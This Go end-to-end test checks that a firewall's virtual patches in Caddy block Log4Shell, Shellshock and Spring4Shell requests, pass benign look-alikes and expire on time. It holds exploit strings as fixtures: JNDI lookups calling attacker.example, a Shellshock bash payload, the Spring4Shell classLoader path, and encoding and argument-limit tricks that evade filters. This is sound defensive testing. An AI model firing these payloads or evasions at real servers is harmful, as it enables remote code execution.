//go:build waf_real_caddy

// A virtual patch against the Caddy release asset (#4112): the patch handler
// loads, blocks the exploit whatever the tenant policy, passes a normal
// request, and is gone once it expires. Run by
// .github/workflows/waf-caddy-e2e.yml with WAF_CADDY_BIN.

package app

import (
	"encoding/binary"
	"net/http"
	"net/url"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/footprintai/containarium/internal/caddytest"
	"github.com/footprintai/containarium/internal/waf/vpatch"
)

const jsonLookup = `{"name":"${jndi:ldap://attacker.example/a}"}`

// wideBody re-encodes ASCII s as UTF-16 (width 2) or UTF-32 (width 4), with a
// byte order mark when bom is set.
func wideBody(s string, width int, bigEndian, bom bool) string {
	if bom {
		s = string(rune(0xfeff)) + s
	}
	var b []byte
	for _, r := range s {
		unit := make([]byte, 4)
		if bigEndian {
			binary.BigEndian.PutUint32(unit, uint32(r))
			unit = unit[4-width:]
		} else {
			binary.LittleEndian.PutUint32(unit, uint32(r))
			unit = unit[:width]
		}
		b = append(b, unit...)
	}
	return string(b)
}

// rawRequest is one request with a path and extra header lines, and a body
// when contentType is set.
func rawRequest(host, method, path string, headers []string, contentType, body string) []string {
	head := method + " " + path + " HTTP/1.1\r\nHost: " + host + "\r\nAccept: */*\r\nConnection: close\r\n"
	for _, h := range headers {
		head += h + "\r\n"
	}
	if contentType != "" {
		head += "Content-Type: " + contentType + "\r\nContent-Length: " + strconv.Itoa(len(body)) + "\r\n"
	}
	return []string{head + "\r\n" + body}
}

// Every catalog entry on one host (#4116): Caddy loads the one handler that
// holds all their rules, each blocks its exploit, and ordinary requests that
// look like them pass.
func TestWAFRealCaddy_VirtualPatchCatalog(t *testing.T) {
	const host = "catalog.waf.test"
	c := caddytest.Start(t, "WAF_CADDY_BIN", host)
	ip, port, hits := caddytest.Backend(t)

	var patches []IngressPatch
	for i, cve := range vpatch.CVEs() {
		patches = append(patches, IngressPatch{ID: "p" + strconv.Itoa(i), CVE: cve, ExpiresAt: patchEpoch.Add(time.Hour)})
	}
	if len(patches) < 3 {
		t.Fatalf("catalog has %d entries, want at least 3", len(patches))
	}
	src := &patchedWAF{staticWAF: staticWAF{def: RouteWAF{Tenant: "acme"}}, block: true,
		patches: map[string][]IngressPatch{host: patches}}
	p := NewProxyManager(c.AdminURL, "waf.test").OfferWAF()
	p.SetIngressWAFSource(src)
	now := patchEpoch
	withClock(p, &now)
	if err := NewRouteSyncJob(nil, p, 0).syncHTTPRoutes([]*RouteRecord{dbRoute(host, ip, port, RouteProtocolHTTP)}); err != nil {
		t.Fatalf("sync: %v", err)
	}
	if o, ok := patchOutcomeFor(t, p, host); !ok || !o.Applied || len(o.IDs) != len(patches) {
		t.Fatalf("patches not applied: %+v (reported %v)", o, ok)
	}

	const shellshock = "() { :;}; /bin/bash -c 'id'"
	const springPattern = "class.module.classLoader.resources.context.parent.pipeline.first.pattern"
	multipart := strings.ReplaceAll("--XX\nContent-Disposition: form-data; name=\""+springPattern+"\"\n\nx\n--XX--\n", "\n", "\r\n")
	// What the engine parses before it stops: its default argument limit.
	filler := strings.Repeat("a=1&", 1000)
	for _, e := range []struct {
		name  string
		req   []string
		block bool
	}{
		{"Log4Shell", caddytest.Log4Shell(t, host), true},
		{"Shellshock in the user agent", rawRequest(host, "GET", "/cgi-bin/status", []string{"User-Agent: " + shellshock}, "", ""), true},
		{"Shellshock in a cookie", rawRequest(host, "GET", "/cgi-bin/status", []string{"Cookie: session=" + shellshock}, "", ""), true},
		{"Shellshock in a JSON value", rawRequest(host, "POST", "/cgi-bin/api", nil, "application/json", `{"x":"`+shellshock+`"}`), true},
		{"Spring4Shell in the query", rawRequest(host, "GET", "/app?"+springPattern+"=x", nil, "", ""), true},
		{"Spring4Shell in a form", rawRequest(host, "POST", "/app", nil, "application/x-www-form-urlencoded", "_"+springPattern+"=x"), true},
		{"Spring4Shell in a multipart field", rawRequest(host, "POST", "/app", nil, "multipart/form-data; boundary=XX", multipart), true},
		{"browser user agent", rawRequest(host, "GET", "/", []string{"User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko)"}, "", ""), false},
		{"named shell function in a header", rawRequest(host, "GET", "/", []string{"X-Note: f() { :; }"}, "", ""), false},
		{"JavaScript in a JSON body", rawRequest(host, "POST", "/api", nil, "application/json", `{"code":"const f = () => { return 1; }"}`), false},
		{"parameters named class", rawRequest(host, "GET", "/app?class=premium&className=Foo&user.address.city=x", nil, "", ""), false},
		{"exploit text as a value", rawRequest(host, "GET", "/search?q="+springPattern, nil, "", ""), false},
		// #4131: past the engine's limit of 1000 parsed parameters, split on
		// ";", a folded or encoded-line-break multipart name; and code and
		// text the rules no longer refuse.
		{"Spring4Shell in the query past the argument limit", rawRequest(host, "GET", "/app?"+filler+springPattern+"=x", nil, "", ""), true},
		{"Spring4Shell in a form past the argument limit", rawRequest(host, "POST", "/app", nil, "application/x-www-form-urlencoded", filler+springPattern+"=x"), true},
		{"Shellshock in the query past the argument limit", rawRequest(host, "GET", "/cgi-bin/status?"+filler+"x="+url.QueryEscape(shellshock), nil, "", ""), true},
		{"Shellshock after a semicolon", rawRequest(host, "GET", "/cgi-bin/status?a=1;x="+url.QueryEscape(shellshock), nil, "", ""), true},
		{"Spring4Shell on a folded multipart line", rawRequest(host, "POST", "/app", nil, "multipart/form-data; boundary=XX",
			strings.Replace(multipart, "form-data; name=", "form-data;\r\n\tname=", 1)), true},
		{"Spring4Shell after an encoded line break", rawRequest(host, "POST", "/app", nil, "multipart/form-data; boundary=XX",
			strings.Replace(multipart, "form-data; name=", `form-data; filename="a%0d%0a.txt"; name=`, 1)), true},
		{"many ordinary parameters", rawRequest(host, "GET", "/app?"+filler+"class=premium", nil, "", ""), false},
		{"Dart and JavaScript code", rawRequest(host, "POST", "/scripts", nil, "text/plain",
			"final f = () {\n  return 1;\n};\nexport default{watch:{\"form.name\"(){return 1}}};\n"), false},
		{"text quoting a part header", rawRequest(host, "POST", "/notes", nil, "text/plain",
			"Content-Disposition: form-data; name=\""+springPattern+"\""), false},
	} {
		if e.block {
			c.Expect(t, hits, e.name, host, e.req, http.StatusForbidden, false)
		} else {
			c.Expect(t, hits, e.name, host, e.req, http.StatusOK, true)
		}
	}
}

func TestWAFRealCaddy_VirtualPatch(t *testing.T) {
	const patched, neighbour = "patched.waf.test", "neighbour.waf.test"
	c := caddytest.Start(t, "WAF_CADDY_BIN", patched, neighbour)
	ip, port, hits := caddytest.Backend(t)

	src := &patchedWAF{staticWAF: staticWAF{def: RouteWAF{Tenant: "acme"}}, block: true,
		patches: map[string][]IngressPatch{patched: {log4shellPatch("p1", patchEpoch.Add(time.Hour))}}}
	p := NewProxyManager(c.AdminURL, "waf.test").OfferWAF()
	p.SetIngressWAFSource(src)
	now := patchEpoch
	withClock(p, &now)
	job := NewRouteSyncJob(nil, p, 0)
	routes := []*RouteRecord{dbRoute(patched, ip, port, RouteProtocolHTTP), dbRoute(neighbour, ip, port, RouteProtocolHTTP)}
	sync := func(step string) {
		t.Helper()
		if err := job.syncHTTPRoutes(routes); err != nil {
			t.Fatalf("%s: sync: %v", step, err)
		}
		if o, ok := patchOutcomeFor(t, p, patched); ok && !o.Applied {
			t.Fatalf("%s: patch not applied: %s", step, o.Reason)
		}
	}
	jsonExploit := caddytest.Request(patched, "POST", "application/json", `{"name":"${jndi:ldap://attacker.example/a}"}`)
	// Encoded forms the application decodes before Log4j sees the string;
	// each got through before the rule decoded them (#4118 review).
	bs := string(rune(0x5c))
	multipart := strings.ReplaceAll("--XX\nContent-Disposition: form-data; name=\"f\"; filename=\"FILENAME\"\nContent-Type: text/plain\n\nCONTENT\n--XX--\n", "\n", "\r\n")
	encoded := []struct{ name, contentType, body string }{
		{"JSON-escaped dollar", "application/json", `{"name":"` + bs + `u0024{jndi:ldap://attacker.example/a}"}`},
		{"JSON-escaped letter", "application/json", `{"name":"${` + bs + `u006andi:ldap://attacker.example/a}"}`},
		{"XML character reference", "application/xml", `<a>&#36;{jndi:ldap://attacker.example/a}</a>`},
		{"multipart file name", "multipart/form-data; boundary=XX",
			strings.NewReplacer("FILENAME", "${jndi:ldap://attacker.example/a}", "CONTENT", "hello").Replace(multipart)},
		{"multipart file content", "multipart/form-data; boundary=XX",
			strings.NewReplacer("FILENAME", "a.txt", "CONTENT", "${jndi:ldap://attacker.example/a}").Replace(multipart)},
		// Whole-body re-encodings JSON and XML parsers decode on their own
		// (#4118 re-review): all reached the backend before t:removeNulls.
		{"UTF-16LE JSON, no BOM or charset", "application/json", wideBody(jsonLookup, 2, false, false)},
		{"UTF-16BE JSON with a BOM", "application/json; charset=utf-16", wideBody(jsonLookup, 2, true, true)},
		{"UTF-32BE JSON", "application/json", wideBody(jsonLookup, 4, true, false)},
		{"UTF-16 XML", "application/xml",
			wideBody(`<?xml version="1.0" encoding="UTF-16"?><a>${jndi:ldap://attacker.example/a}</a>`, 2, false, true)},
	}

	for _, tenant := range []struct {
		name string
		rw   RouteWAF
	}{
		{"tenant OFF", RouteWAF{Tenant: "acme"}},
		{"tenant DETECT", optedIn("acme", IngressWAFPolicy{})},
	} {
		src.def = tenant.rw
		sync(tenant.name)
		c.Expect(t, hits, tenant.name+", Log4Shell", patched, caddytest.Log4Shell(t, patched), http.StatusForbidden, false)
		c.Expect(t, hits, tenant.name+", Log4Shell in a JSON body", patched, jsonExploit, http.StatusForbidden, false)
		for _, e := range encoded {
			c.Expect(t, hits, tenant.name+", Log4Shell as "+e.name, patched,
				caddytest.Request(patched, "POST", e.contentType, e.body), http.StatusForbidden, false)
		}
		c.Expect(t, hits, tenant.name+", JSON body with an ordinary escape", patched,
			caddytest.Request(patched, "POST", "application/json", `{"price":"`+bs+`u00245"}`), http.StatusOK, true)
		c.Expect(t, hits, tenant.name+", UTF-16 JSON with a template", patched,
			caddytest.Request(patched, "POST", "application/json; charset=utf-16",
				wideBody(`{"greeting":"hello ${name}, see ${url}"}`, 2, false, true)), http.StatusOK, true)
		c.Expect(t, hits, tenant.name+", plain GET", patched, caddytest.Request(patched, "GET", "", ""), http.StatusOK, true)
		c.Expect(t, hits, tenant.name+", Log4Shell to an unpatched host", neighbour, caddytest.Log4Shell(t, neighbour), http.StatusOK, true)
	}

	// Expired: nothing removed it from the source, and the exploit's bytes
	// reach the server again.
	src.def = RouteWAF{Tenant: "acme"}
	now = patchEpoch.Add(time.Hour)
	sync("expired")
	if _, ok := patchOutcomeFor(t, p, patched); ok {
		t.Error("an expired patch is reported")
	}
	c.Expect(t, hits, "expired, Log4Shell", patched, caddytest.Log4Shell(t, patched), http.StatusOK, true)
	c.Expect(t, hits, "expired, plain GET", patched, caddytest.Request(patched, "GET", "", ""), http.StatusOK, true)
}
